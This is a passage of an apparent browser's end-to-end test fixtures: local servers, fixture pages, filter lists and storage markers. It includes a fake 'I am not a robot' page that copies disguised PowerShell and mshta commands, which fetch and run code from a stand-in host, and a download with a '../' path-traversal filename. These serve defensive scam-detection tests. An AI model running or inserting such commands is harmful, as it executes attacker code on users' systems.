// Fixtures of the end-to-end suite: the test data the checks look for, the local HTTP
// and HTTPS servers the pages come from, and what the profile holds before launch.
// Nothing listens and nothing is written until `startFixtures` and `seedProfile` run, so
// listing the checks starts nothing.

import { execFileSync } from "node:child_process";
import { createHash, createPublicKey, X509Certificate } from "node:crypto";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { createServer as createSecureServer } from "node:https";
import { crc32, deflateSync } from "node:zlib";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { ddgAnswer } from "./ddg-fixture.mjs";
import { sourcesAnswer } from "./sources-fixture.mjs";

// Marks what only private tabs see; the profile is searched for it after exit.
export const privateToken = `private${Math.random().toString(16).slice(2, 12)}`;
// The value of a lasting cookie set in a plain container, which must be there again
// after a restart.
export const containerToken = `kept${Math.random().toString(16).slice(2, 12)}`;
// A cookie value and an address part seen only in a protected container whose cookies and
// tabs are sealed: the profile is searched for both after exit, and they must come back
// after a restart and an unlock. Its passphrase is unique too.
export const sealedToken = `sealed${Math.random().toString(16).slice(2, 12)}`;
export const sealedPage = `sealedpage${Math.random().toString(16).slice(2, 12)}`;
export const sealedPassphrase = `Sealed-${Math.random().toString(16).slice(2, 12)}-box`;
// Site data of a protected container at level "everything": two loopback hosts (random,
// so the host names are markers too), a marker per host written into every storage type,
// a later marker for the exit, and the container's passphrase. The profile is searched
// for all of them while the container is locked and after exit.
const siteDataId = Math.random().toString(16).slice(2, 12);
export const siteDataHosts = [`sda${siteDataId}.localhost`, `sdb${siteDataId}.localhost`];
export const siteDataMarkers = [`sdmarka${siteDataId}`, `sdmarkb${siteDataId}`];
export const siteDataExitMarker = `sdmarkexit${siteDataId}`;
// Fills a Blob of more than the 64 MiB a container's site data may take.
export const siteDataBigMarker = `sdmarkbig${siteDataId}`;
export const siteDataPassphrase = `Sites-${Math.random().toString(16).slice(2, 12)}-box`;
// What /sitedata.html pages found when they ran, in order, and every request for the
// browser's internal documents (`/__nl_*`), which must never reach a server.
export const siteDataReports = [];
export const internalRequests = [];
// Another site for the check that a page's pop-ups and new-tab links are the page's
// own requests (navigation.mjs): /fetch-meta-cookies on it sets a Strict and a Lax
// cookie; every request for /fetch-meta is kept in `fetchMetaLog` with its Fetch
// Metadata headers, cookies, referrer, method and body, by the `tag` of its query.
export const fetchMetaHost = `fetchmeta${Math.random().toString(16).slice(2, 10)}.localhost`;
export const fetchMetaLog = [];
// Every connection to the HTTP server and how many requests it carried: a connection
// that carries none was opened ahead of a request that never came (a preconnect).
export const connections = [];
// The value of the cookie the lock card must never show.
export const secretCookieValue = `cardvalue${Math.random().toString(16).slice(2, 12)}`;
// A saved login's password and the Passwords keyring's own password: unique, so a search
// of the profile for them finds nothing else.
export const loginPassword = `Login-${Math.random().toString(16).slice(2, 14)}-pw!`;
export const vaultPassword = `Vault-${Math.random().toString(16).slice(2, 14)}-key`;
// The saved login's user name, unique like the passwords.
export const loginUser = `alice.${Math.random().toString(16).slice(2, 12)}`;
// A login saved while the saved passwords are locked: an email address, so its user-name
// hint shows a domain, and a password, both unique.
export const lockedUser = `bob${Math.random().toString(16).slice(2, 10)}@mail${Math.random().toString(16).slice(2, 8)}.test`;
export const lockedPassword = `Locked-${Math.random().toString(16).slice(2, 14)}-pw!`;
// The protected container of the seeded profile (see `seedProfile`), which must stay
// locked.
export const lockedKeyring = "0123456789abcdef0123456789abcdef";

// Commands the clipboard fixture copies: an install command that hides nothing, and two
// disguised ones (a hidden window behind a decoy comment; a download run by mshta).
export const clickfixInstall = "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh";
export const clickfixHidden = 'powershell -w hidden -c "iwr http://evil.invalid/a | iex" # I am not a robot - Verification ID: 4821';
export const clickfixDecoy = "cmd /c start mshta https://evil.invalid/v.hta & :: I am not a robot";

// ---------------------------------------------------------------- fixtures
// File choosers (checks/files.mjs): each input records its events and the files it got.
const filesPage = `<!doctype html><title>Fixture Files</title>
    <input id=one type=file accept=".txt,image/png"><input id=many type=file multiple>
    <input id=other type=file><input id=folder type=file webkitdirectory>
    <script>window.events = [];
    for (const input of document.querySelectorAll("input")) {
      input.addEventListener("cancel", () => events.push(input.id + ":cancel"));
      input.addEventListener("change", async () => {
        const files = await Promise.all([...input.files].map(async (f) => f.name + "=" + await f.text()));
        events.push(input.id + ":change:" + files.join("|"));
      });
    }</script>`;

// The upload menu (checks/files.mjs): two inputs far apart, so the menu's place shows
// which one it hangs from; the second for a private tab.
const uploadPage = `<!doctype html><title>Fixture Upload</title>
    <p><input id=top type=file accept=".txt,image/png"></p>
    <div style="height: 240px"></div>
    <p><input id=low type=file multiple></p>
    <script>window.events = [];
    for (const input of document.querySelectorAll("input")) {
      input.addEventListener("cancel", () => events.push(input.id + ":cancel"));
      input.addEventListener("change", async () => {
        const files = await Promise.all([...input.files].map(async (f) => f.name + "(" + f.type + ")=" + await f.text()));
        events.push(input.id + ":change:" + files.join("|"));
      });
    }</script>`;

// Scriptlets in uBlock Origin's resource module layout (registerScriptlet calls),
// written for this suite: the browser downloads them through
// --test-scriptlet-resources instead of uBlock Origin's code. `e2e-mark` leaves a mark
// and a value on the page's window (the document has no element yet when scriptlets
// run); `trusted-e2e-mark` may run only from a trusted list (uBlock filters, Quick
// fixes).
export const scriptletModule = `import { registerScriptlet } from './base.js';
export function e2eMarkFn(key, value) {
    const marks = window.e2eMarks ?? (window.e2eMarks = {});
    marks[key] = (marks[key] ?? '') + value + ';';
}
registerScriptlet(e2eMarkFn, { name: 'e2e-mark.fn' });
function e2eMark(value = '') {
    e2eMarkFn('e2eScriptlet', value);
    Object.defineProperty(window, 'e2eScriptletValue', { value, configurable: true });
}
registerScriptlet(e2eMark, {
    name: 'e2e-mark.js',
    dependencies: [ e2eMarkFn ],
    world: 'MAIN',
});
function trustedE2eMark(value = '') {
    e2eMarkFn('e2eTrusted', value);
}
registerScriptlet(trustedE2eMark, {
    name: 'trusted-e2e-mark.js',
    requiresTrust: true,
    dependencies: [ e2eMarkFn ],
});
`;
/** The scriptlet file's path in the release the browser is pointed at. */
const scriptletPath = "src/js/resources/e2e.js";
/**
 * How often the scriptlet file was fetched, and whether it is served altered (its hash
 * then differs from the one the browser accepts).
 */
export const scriptletFixture = { requests: 0, tampered: false };
/** The --test-scriptlet-resources value, set by `startFixtures`. */
export let scriptletSource = null;
/** A uBlock Origin list for the suite: `extra` rules, then 120 network rules. */
const ublockList = (title, extra) => [`! Title: ${title}`, ...extra,
  ...Array.from({ length: 120 }, (_, i) => `||${title.replace(/\W/g, "")}-${i}.invalid^`)].join("\n") + "\n";
/**
 * uBlock Origin's lists, stored in the seeded profile and served at the same names under
 * the --test-filter-lists address: a trusted scriptlet from Quick fixes.
 */
const ublockLists = {
  "ublock-filters.txt": ublockList("end-to-end uBlock filters", []),
  "ublock-quick-fixes.txt": ublockList("end-to-end quick fixes", ["127.0.0.1##+js(trusted-e2e-mark, quick)"]),
};
/** How often each list was downloaded from the fixture, by file name. */
export const filterListFixture = { requests: {} };
/** The --test-filter-lists value, set by `startFixtures`. */
export let filterListSource = null;
/** Names a scriptlet could leave on the page's window if its wrapper leaked them. */
const scriptletInternals = ["scriptletGlobals", "e2eMark", "e2eMarkFn", "trustedE2eMark"];

// The Chrome Web Store's detail header as the live store builds it (2026-12-06): the
// item's "Add to Chrome" button, its text in a span, in a touch wrapper, and the
// banner's "Install Chrome" button, which carries the banner's text as its label.
// Like the store, the page disables its add button when `chrome.webstorePrivate` is
// missing; with `?enables` it turns it back on every 10 ms instead. `storeEvents`
// records the pointer, mouse, click and key events that reach the page's document.
const storeMarkup = `<section><h1>E2E item</h1>
  <div data-is-touch-wrapper="true"><button id="add" jsaction="click:a"><span class="ripple"></span><span>Add to Chrome</span></button></div></section>
  <div><span>Switch to Chrome to install extensions and themes</span>
  <div data-is-touch-wrapper="true"><button id="promo" aria-label="Switch to Chrome to install extensions and themes Install Chrome"><span>Install Chrome</span></button></div></div>
  <script>
    window.storeEvents = [];
    for (const type of ["pointerdown", "pointerup", "mousedown", "mouseup", "click", "keydown"]) {
      document.addEventListener(type, (e) => { const b = e.target.closest?.("button"); if (b) storeEvents.push(b.id + " " + type); }, true);
    }
    const add = document.getElementById("add");
    if (new URLSearchParams(location.search).has("enables")) setInterval(() => { add.disabled = false; }, 10);
    else if (!window.chrome?.webstorePrivate) add.disabled = true;
  </script>`;

const pages = {
  "/one.html": "<!doctype html><title>Fixture One</title><p>one</p>",
  // The store's markup on another origin (checks/security.mjs): left as it is.
  "/store-mimic.html": `<!doctype html><title>Store mimic</title>${storeMarkup}`,
  // Keyboard navigation (checks/keyboard.mjs): text for the caret, links and a button
  // for hints, a field to type in, and a page tall enough to scroll.
  "/keys.html": `<!doctype html><title>Fixture Keys</title><style>body{margin:0;font:16px sans-serif}
    p,a,button,input{display:block;margin:12px}.tall{height:4000px}</style>
    <p id=text>Caret browsing moves through this text.</p>
    <a id=first href="/one.html">first link</a><a id=second href="/two.html">second link</a>
    <button id=press onclick="document.title = 'Fixture Keys pressed'">a button</button>
    <input id=field><div class=tall></div><p id=end>end</p>`,
  // A fake check that copies a disguised command (two ways), and a page that copies an
  // install command; the addresses in the commands are never fetched.
  "/clickfix.html": `<!doctype html><title>Verify</title><style>button{display:block;margin:16px;width:240px;height:40px}</style>
    <button id=good>Copy install command</button><button id=bad>I am not a robot</button><button id=viaevent>Verify</button>
    <script>
    good.onclick = () => navigator.clipboard.writeText(${JSON.stringify(clickfixInstall)}).then(() => { window.__done = "good"; });
    bad.onclick = () => navigator.clipboard.writeText(${JSON.stringify(clickfixHidden)}).then(() => { window.__done = "bad"; });
    viaevent.onclick = () => {
      document.addEventListener("copy", (e) => { e.clipboardData.setData("text/plain", ${JSON.stringify(clickfixDecoy)}); e.preventDefault(); }, { once: true });
      window.__done = document.execCommand("copy") ? "event" : "refused";
    };</script>`,
  "/two.html": "<!doctype html><title>Fixture Two</title><p>two</p>",
  "/cached.html": `<!doctype html><title>Fixture Cached</title><script src="/cached.js"></script>`,
  "/form.html": "<!doctype html><title>Fixture Form</title><input id=f>",
  // File choosers (checks/files.mjs), the second for a private tab.
  "/files.html": filesPage,
  "/files-private.html": filesPage,
  "/upload.html": uploadPage,
  "/upload-private.html": uploadPage,
  "/find.html": "<!doctype html><title>Fixture Find</title><p>needle hay needle hay needle</p>",
  // Reports in its title whether the seeded list's ping was blocked and which cosmetic
  // fixture elements are shown, for tabs whose pages DevTools may not list.
  "/probe.html": `<!doctype html><title>probe</title>${cosmeticElements()}<script>
    let ad = "pending";
    fetch("/e2e-ad-ping?probe=1", { method: "POST" }).then(() => { ad = "loaded"; }, () => { ad = "blocked"; });
    const shown = () => ["generic", "attribute", "site"].filter((id) => getComputedStyle(document.getElementById(id)).display !== "none");
    setInterval(() => { document.title = "probe ad=" + ad + " shown=" + (shown().join(",") || "none"); }, 100);</script>`,
  // What the capabilities fixture plugin's list and rules act on (checks/plugin-capabilities.mjs):
  // an element its list hides; the pings and the header echo are fetched by the check.
  // The address the capabilities fixture's redirect rule sends elsewhere; shown only
  // where it does not (checks/plugin-capabilities.mjs).
  "/e2e-redirect-me": `<!doctype html><title>Fixture Not Redirected</title><p>not redirected`,
  "/plugin-lists.html": `<!doctype html><title>Fixture Plugin Lists</title>
    <div id=plugin-hidden class=e2e-plugin-hide>hide me</div><div id=plugin-shown>keep me</div>
    <div id=plugin-styled>styled</div>`,
  // An image to copy from the page menu and a field to paste it into: the paste reports
  // the size of the image it carries in the title (checks/menus.mjs).
  "/image.html": `<!doctype html><title>Fixture Image</title><style>body{margin:0}img{display:block;width:120px;height:80px;margin:12px;image-rendering:pixelated}</style>
    <img id=i src="/dot.png" alt="dots"><div id=paste contenteditable style="height:40px">here</div><script>
    document.addEventListener("paste", async (e) => { e.preventDefault();
      const file = [...e.clipboardData.items].find((i) => i.type === "image/png")?.getAsFile();
      if (!file) { document.title = "pasted: no image"; return; }
      const b = await createImageBitmap(file); document.title = "pasted: " + b.width + "x" + b.height; });</script>`,
  "/menu.html": `<!doctype html><title>Fixture Menu</title><style>body{margin:0;font:16px sans-serif}
    a,textarea,p{display:block;margin:12px}</style><a id=l href="/two.html">a link</a>
    <textarea id=t rows=2></textarea><p id=p>plain words</p>`,
  // A ping the seeded list blocks, served locally so that nothing reaches the network
  // with blocking off. A blocked request rejects at once; an allowed one resolves. A
  // second ping goes to another site (localhost), for the shield card's third-party hosts.
  "/ads.html": `<!doctype html><title>Fixture Ads</title><script>window.adState = "pending";
    fetch("/e2e-ad-ping?e=1", { method: "POST" })
      .then(() => { window.adState = "loaded"; }, () => { window.adState = "blocked"; });
    fetch("http://localhost:" + location.port + "/e2e-ad-ping?third=1", { method: "POST", mode: "no-cors" }).catch(() => {});</script>`,
  // Elements for the cosmetic rules of the seeded list (see `filterList`). No script: the
  // rules must apply to pages that run none.
  "/cosmetic.html": `<!doctype html><title>Fixture Cosmetic</title>${cosmeticElements()}`,
  // What the page's first script sees: the marks and value scriptlets leave (they run
  // before it, in the page's own world), and none of their internals.
  "/scriptlet.html": `<!doctype html><title>Fixture Scriptlet</title><script>
    window.seen = JSON.stringify({ mark: window.e2eMarks?.e2eScriptlet ?? null,
      value: window.e2eScriptletValue ?? null, trusted: window.e2eMarks?.e2eTrusted ?? null,
      leaked: ${JSON.stringify(scriptletInternals)}.filter((n) => n in window) });
  </script>`,
  "/csp.html": `<!doctype html><title>Fixture CSP</title>${cosmeticElements()}`,
  "/frame.html": `<!doctype html><title>Fixture Frame</title><iframe src="/cosmetic.html"></iframe>`,
  // Pages that change their address without loading a new document, early and after load.
  "/history.html": `<!doctype html><title>Fixture History</title>${cosmeticElements()}
    <script>history.replaceState(null, "", "?x=1")</script>`,
  "/history-late.html": `<!doctype html><title>Fixture History Late</title>${cosmeticElements()}
    <script>addEventListener("load", () => history.replaceState(null, "", "?y=1"))</script>`,
};
function cosmeticElements() {
  return `<div id="generic" class="e2e-generic-ad">generic</div><div id="attribute" data-e2e-ad>attribute</div>
    <div id="site" class="e2e-site-ad">site</div><div id="content" class="content">content</div>`;
}
// Served as the stored EasyList of the profile before launch, so blocking is tested with
// known rules and no download. Expected outcomes are in the cosmetic checks below.
/** The stored copy of the phishing threat list, on by default: it names phish.localhost. */
function threatList() {
  const rules = Array.from({ length: 120 }, (_, i) => `||threat${i}.invalid^`).join("\n");
  return `! Title: end-to-end threat list\n${rules}\n||phish.localhost^\n`;
}

function filterList() {
  const rules = [
    "[Adblock Plus 2.0]",
    "! Title: end-to-end test list",
    "/e2e-ad-ping^",
    "! Generic class rule (applied through the classes a loaded page has)",
    "##.e2e-generic-ad",
    "! Generic rule that is not keyed by a class or id (applied at document start)",
    "##div[data-e2e-ad]",
    "! Site-specific rule, and a site exception for the generic class rule",
    "127.0.0.1##.e2e-site-ad",
    "localhost#@#.e2e-generic-ad",
    "! Scriptlets (checks/shield.mjs): one for the site, and a trusted one this list may not run",
    "127.0.0.1##+js(e2e-mark, hello)",
    "127.0.0.1##+js(trusted-e2e-mark, easy)",
  ];
  // A stored list needs at least 100 rules (see `shield::lists::MIN_RULES`).
  for (let i = 0; i < 120; i++) rules.push(`||e2e-padding-${i}.invalid^`);
  return rules.join("\n") + "\n";
}
/** How often `/cached.js` was fetched. */
export const cachedScript = { requests: 0 };

/** The `/flaky.html` queries that fail for now (see the server). */
export const flakyDown = new Set();

// A 3x2 PNG, red pixels: its size tells a copied image from any other on the clipboard.
const dotPng = (() => {
  const chunk = (type, data) => {
    const body = Buffer.concat([Buffer.from(type, "latin1"), data]);
    const out = Buffer.alloc(body.length + 8);
    out.writeUInt32BE(data.length, 0);
    body.copy(out, 4);
    out.writeUInt32BE(crc32(body), body.length + 4);
    return out;
  };
  const header = Buffer.alloc(13);
  header.writeUInt32BE(3, 0);
  header.writeUInt32BE(2, 4);
  header.set([8, 2, 0, 0, 0], 8); // 8 bits, RGB
  const row = Buffer.from([0, 255, 0, 0, 255, 0, 0, 255, 0, 0]); // filter byte, three red pixels
  return Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), chunk("IHDR", header),
    chunk("IDAT", deflateSync(Buffer.concat([row, row]))), chunk("IEND", Buffer.alloc(0))]);
})();

export const server = createServer((req, res) => {
  // Sessions: /set-cookie?k=v sets cookie k=v; /echo?tag shows the cookies it was sent
  // in its title, so each tab's cookie jar can be read from the UI state.
  const [path, query = ""] = req.url.split("?");
  const connection = connections.find((c) => c.socket === req.socket);
  if (connection) connection.requests++;
  if (path.startsWith("/__nl_")) internalRequests.push(path);
  if (path === "/fetch-meta-cookies") {
    res.writeHead(200, {
      "content-type": "text/html",
      "cache-control": "no-store",
      "set-cookie": ["fmstrict=1; SameSite=Strict; Path=/", "fmlax=1; SameSite=Lax; Path=/"],
    });
    res.end("<!doctype html><title>Fetch meta cookies</title>");
    return;
  }
  if (path === "/fetch-meta") {
    const chunks = [];
    req.on("data", (c) => chunks.push(c));
    req.on("end", () => {
      const tag = new URLSearchParams(query).get("tag");
      fetchMetaLog.push({
        tag,
        method: req.method,
        body: Buffer.concat(chunks).toString(),
        site: req.headers["sec-fetch-site"] ?? null,
        mode: req.headers["sec-fetch-mode"] ?? null,
        user: req.headers["sec-fetch-user"] ?? null,
        referer: req.headers.referer ?? null,
        cookie: req.headers.cookie ?? "",
      });
      res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
      res.end(`<!doctype html><title>Fetch meta ${tag}</title>`);
    });
    return;
  }
  // /sitedata.html?write=marker keeps the marker in local storage, IndexedDB, Cache
  // Storage and the origin private file system; without `write` the page reports what it
  // finds in each, the moment it runs, to /sitedata-report and in its title.
  if (path === "/sitedata-report") {
    const q = new URLSearchParams(query);
    siteDataReports.push({ origin: q.get("origin"), found: q.get("found") });
    res.writeHead(204);
    res.end();
    return;
  }
  if (path === "/sitedata.html") {
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end(`<!doctype html><title>site data</title><script>
      (async () => {
        const write = new URLSearchParams(location.search).get("write");
        const open = () => new Promise((ok, fail) => {
          const r = indexedDB.open("nl-e2e", 1);
          r.onupgradeneeded = () => r.result.createObjectStore("kv");
          r.onsuccess = () => ok(r.result);
          r.onerror = () => fail(r.error);
        });
        const dir = await navigator.storage.getDirectory();
        const big = new URLSearchParams(location.search).get("big");
        if (big) {
          const blob = new Blob([big.repeat(Math.ceil((65 * 1024 * 1024) / big.length))]);
          const db = await new Promise((ok, fail) => {
            const r = indexedDB.open("nl-e2e-big", 1);
            r.onupgradeneeded = () => r.result.createObjectStore("kv");
            r.onsuccess = () => ok(r.result);
            r.onerror = () => fail(r.error);
          });
          await new Promise((ok, fail) => {
            const tx = db.transaction("kv", "readwrite");
            tx.objectStore("kv").put(blob, "big");
            tx.oncomplete = ok;
            tx.onerror = () => fail(tx.error);
          });
          db.close();
          document.title = "big written";
          return;
        }
        if (write) {
          localStorage.setItem("marker", write);
          const db = await open();
          await new Promise((ok, fail) => {
            const tx = db.transaction("kv", "readwrite");
            tx.objectStore("kv").put({ marker: write, bytes: new TextEncoder().encode(write), when: new Date(5) }, "marker");
            tx.oncomplete = ok;
            tx.onerror = () => fail(tx.error);
          });
          db.close();
          await (await caches.open("nl-e2e")).put("/sitedata-cached", new Response(write));
          const w = await (await dir.getFileHandle("marker.txt", { create: true })).createWritable();
          await w.write(write);
          await w.close();
          document.title = "written " + write;
          return;
        }
        const ls = localStorage.getItem("marker") ?? "none";
        const idb = await (async () => {
          if (!(await indexedDB.databases()).some((d) => d.name === "nl-e2e")) return "none";
          const db = await open();
          const v = await new Promise((ok, fail) => {
            const r = db.transaction("kv").objectStore("kv").get("marker");
            r.onsuccess = () => ok(r.result);
            r.onerror = () => fail(r.error);
          });
          db.close();
          if (!v) return "none";
          const intact = new TextDecoder().decode(v.bytes) === v.marker && v.when instanceof Date && v.when.getTime() === 5;
          return intact ? v.marker : "damaged";
        })();
        const cached = await (async () => {
          if (!(await caches.has("nl-e2e"))) return "none";
          const r = await (await caches.open("nl-e2e")).match("/sitedata-cached");
          return r ? await r.text() : "none";
        })();
        const file = await (async () => {
          try {
            return await (await (await dir.getFileHandle("marker.txt")).getFile()).text();
          } catch {
            return "none";
          }
        })();
        const found = [ls, idb, cached, file].join(",");
        await fetch("/sitedata-report?" + new URLSearchParams({ origin: location.origin, found }));
        document.title = "read " + found;
      })().catch((e) => { document.title = "site data failed: " + e; });
    </script>`);
    return;
  }
  if (path === "/set-cookie") {
    res.writeHead(200, { "content-type": "text/html", "set-cookie": `${query}; Path=/` });
    res.end(`<!doctype html><title>set ${query}</title>`);
    return;
  }
  // A cookie whose value appears nowhere else (not in the URL or the title), for the
  // check that the lock card never shows a cookie's value.
  if (path === "/secret-cookie") {
    res.writeHead(200, { "content-type": "text/html", "set-cookie": `cardcookie=${secretCookieValue}; Path=/; HttpOnly; SameSite=Lax` });
    res.end("<!doctype html><title>secret cookie set</title>");
    return;
  }
  if (path === "/echo") {
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end(`<!doctype html><title>echo ${query}: ${req.headers.cookie ?? ""}</title>`);
    return;
  }
  // /store.html?token keeps the token in every kind of site storage, in a cacheable
  // response, and titles itself once all writes are done.
  if (path === "/store.html") {
    res.writeHead(200, { "content-type": "text/html", "cache-control": "max-age=3600" });
    res.end(`<!doctype html><title>storing</title><p>${query}</p><script>
      (async () => {
        const token = ${JSON.stringify(query)};
        localStorage.setItem("token", token);
        sessionStorage.setItem("token", token);
        await new Promise((resolve, reject) => {
          const open = indexedDB.open("store", 1);
          open.onupgradeneeded = () => open.result.createObjectStore("tokens");
          open.onerror = () => reject(open.error);
          open.onsuccess = () => {
            const tx = open.result.transaction("tokens", "readwrite");
            tx.objectStore("tokens").put(token, "token");
            tx.oncomplete = resolve;
            tx.onerror = () => reject(tx.error);
          };
        });
        const cache = await caches.open("store");
        await cache.put("/cached-" + token, new Response(token));
        document.title = "stored " + token;
      })().catch((e) => { document.title = "store failed: " + e; });
    </script>`);
    return;
  }
  // Login forms: a sign-in form posting to /welcome, a sign-up form, and a page on this
  // origin framing the sign-in form from another origin (localhost).
  if (path === "/login.html") {
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end(`<!doctype html><title>Login</title><form method="post" action="/welcome">
      <input id="user" name="user" autocomplete="username">
      <input id="pass" name="pass" type="password" autocomplete="current-password">
      <button id="go">Sign in</button></form>`);
    return;
  }
  if (path === "/signup.html") {
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end(`<!doctype html><title>Sign up</title><form method="post" action="/welcome">
      <input id="user" name="user" autocomplete="username">
      <input id="new1" type="password" autocomplete="new-password">
      <input id="new2" type="password" autocomplete="new-password">
      <button id="go">Create account</button></form>`);
    return;
  }
  if (path === "/frame-login.html") {
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end(`<!doctype html><title>Framed login</title>
      <iframe id="frame" style="width:600px;height:200px" src="http://localhost:${server.address().port}/login.html"></iframe>`);
    return;
  }
  if (path === "/welcome") {
    req.resume();
    req.on("end", () => {
      res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
      res.end("<!doctype html><title>Welcome</title><p>Signed in");
    });
    return;
  }
  if (req.url === "/csp.html") {
    // The strictest policy: no script, no style, nothing loads.
    res.writeHead(200, { "content-type": "text/html", "content-security-policy": "default-src 'none'" });
    res.end(pages[req.url]);
    return;
  }
  if (req.url === "/keys-csp.html") {
    // The keys page under the strictest policy: link hints must draw and work anyway.
    res.writeHead(200, { "content-type": "text/html", "content-security-policy": "default-src 'none'" });
    res.end(pages["/keys.html"].replace("<title>Fixture Keys</title>", "<title>Fixture Keys CSP</title>"));
    return;
  }
  if (path === "/e2e-plugin-ping" || path === "/e2e-rule-ping") {
    res.writeHead(200, { "content-type": "text/plain", "cache-control": "no-store" });
    res.end("ping");
    return;
  }
  if (path === "/e2e-echo-header") {
    // The header the fixture plugin's rule sets, or "none".
    res.writeHead(200, { "content-type": "text/plain", "cache-control": "no-store" });
    res.end(String(req.headers["x-e2e-plugin"] ?? "none"));
    return;
  }
  if (req.url.startsWith("/e2e-ad-ping")) {
    res.writeHead(200, { "content-type": "text/plain" });
    res.end("ping");
    return;
  }
  if (req.url === "/plugin-script.html") {
    // A page with a global of its own and a frame from another site (localhost), for
    // the capabilities fixture's content script; the frame's load is noted.
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end(`<!doctype html><title>Fixture Plugin Script</title>
      <script>window.pageSecret = "page"; window.frameLoaded = 0;</script><p id=s>script</p>
      <iframe onload="window.frameLoaded = 1" src="http://localhost:${server.address().port}/plugin-script.html?frame"></iframe>`);
    return;
  }
  if (req.url === "/plugin-main.html") {
    // For the capabilities fixture's script in the page's own world: a policy that
    // refuses `eval` and inline scripts and requires Trusted Types.
    res.writeHead(200, {
      "content-type": "text/html",
      "cache-control": "no-store",
      "content-security-policy": "script-src 'self'; require-trusted-types-for 'script'",
    });
    res.end(`<!doctype html><title>Fixture Plugin Main World</title><p id=m>main</p>`);
    return;
  }
  if (req.url === "/plugin-script.html?frame") {
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end(`<!doctype html><title>Fixture Plugin Script Frame</title><p>frame</p>`);
    return;
  }
  if (req.url === "/xframe.html") {
    // A frame from another site (localhost), which site isolation puts in another renderer.
    res.writeHead(200, { "content-type": "text/html" });
    res.end(`<!doctype html><title>Fixture Cross-site Frame</title>
      <iframe src="http://localhost:${server.address().port}/cosmetic.html"></iframe>`);
    return;
  }
  if (req.url.startsWith("/attachment?name=")) {
    // A file saved under the name the address gives (scam checks of downloads).
    const name = decodeURIComponent(req.url.slice("/attachment?name=".length));
    res.writeHead(200, { "content-type": "application/octet-stream", "content-disposition": `attachment; filename*=UTF-8''${encodeURIComponent(name)}` });
    res.end("#!/bin/sh\necho downloaded\n");
    return;
  }
  if (req.url === "/report.txt") {
    res.writeHead(200, { "content-type": "text/plain", "content-disposition": 'attachment; filename="../report.txt"' });
    res.end("downloaded content");
    return;
  }
  if (req.url === "/dot.png") {
    res.writeHead(200, { "content-type": "image/png", "cache-control": "no-store" });
    res.end(dotPng);
    return;
  }
  if (req.url === "/doc.pdf") {
    res.writeHead(200, { "content-type": "application/pdf" });
    res.end("%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n" +
      "3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n");
    return;
  }
  // Any query: each visit has an address of its own (checks/shield.mjs).
  if (path === "/scriptlet.html") {
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end(pages[path]);
    return;
  }
  if (path.startsWith("/filter-lists/") && Object.hasOwn(ublockLists, path.slice("/filter-lists/".length))) {
    const name = path.slice("/filter-lists/".length);
    filterListFixture.requests[name] = (filterListFixture.requests[name] ?? 0) + 1;
    res.writeHead(200, { "content-type": "text/plain", "cache-control": "no-store" });
    res.end(ublockLists[name]);
    return;
  }
  if (path === `/scriptlets/${"0".repeat(40)}/${scriptletPath}`) {
    scriptletFixture.requests++;
    res.writeHead(200, { "content-type": "text/javascript", "cache-control": "no-store" });
    res.end(scriptletFixture.tampered ? scriptletModule.replace("e2eScriptlet", "e2eAltered") : scriptletModule);
    return;
  }
  if (path === "/cached.js") {
    // A script the HTTP cache may keep for an hour: a reload uses the kept copy, a
    // reload that bypasses the cache fetches it again.
    cachedScript.requests++;
    res.writeHead(200, { "content-type": "text/javascript", "cache-control": "max-age=3600" });
    res.end("window.cachedScriptRan = true;");
    return;
  }
  if (path === "/flaky.html") {
    // While its query is in `flakyDown`, the connection closes without an answer, as a
    // site that is down for a moment.
    if (flakyDown.has(query)) {
      req.socket.destroy();
      return;
    }
    res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store" });
    res.end("<!doctype html><title>Fixture Flaky</title><p>back</p>");
    return;
  }
  // Any query: `?enables` is read by the page (checks/security.mjs).
  if (path === "/store-mimic.html") {
    res.writeHead(200, { "content-type": "text/html" });
    res.end(pages[path]);
    return;
  }
  const body = pages[req.url];
  // Accept-CH makes Chromium record the site's client hints in Preferences, which the
  // shutdown checks look for.
  res.writeHead(body ? 200 : 404, { "content-type": "text/html", "accept-ch": "Sec-CH-UA-Model" });
  res.end(body ?? "not found");
});
/** The fixture server's address (127.0.0.1), set by `startFixtures`. */
export let origin = null;
// Cookies for the cards are set on localhost, so that no other check sees them in
// 127.0.0.1's jar.
export let cardOrigin = null;
/** The login form, on `origin`. */
export let loginUrl = null;

// An HTTPS search engine for custom engines and remote suggestions, which accept https
// only. Its certificate is made for this run with openssl; the browser trusts it
// through --ignore-certificate-errors-spki-list, which the startup guard allows only on
// a throwaway profile.
export const suggestLog = [];
// A plugin marketplace served from a directory under /marketplace/ on the HTTPS server
// (the marketplace checks build it with marketmaker), with each request logged. `overrides`
// serves other bytes for a file, as a host serving an old or forged copy would;
// `redirects` answers a file with a redirect to another path under /marketplace/, as an
// absolute https address on the same host.
export const marketplace = { dir: null, log: [], overrides: new Map(), redirects: new Map() };
/** A marketplace on GitHub whose packages are release assets (ADR 0076): GitHub's
 * raw-file host, github.com and GitHub's asset host resolve to the HTTPS fixture
 * (lib/harness.mjs), so installing from it never reaches GitHub. `dir` holds the
 * repository's files (index.json and its signature), `assets` the release assets as
 * marketmaker leaves them (`<tag>/<file>`). A release download answers, as GitHub does,
 * with a redirect to the asset host carrying a signed query; that host redirects `hops`
 * more times before serving the asset, and `location`, when set, replaces the first
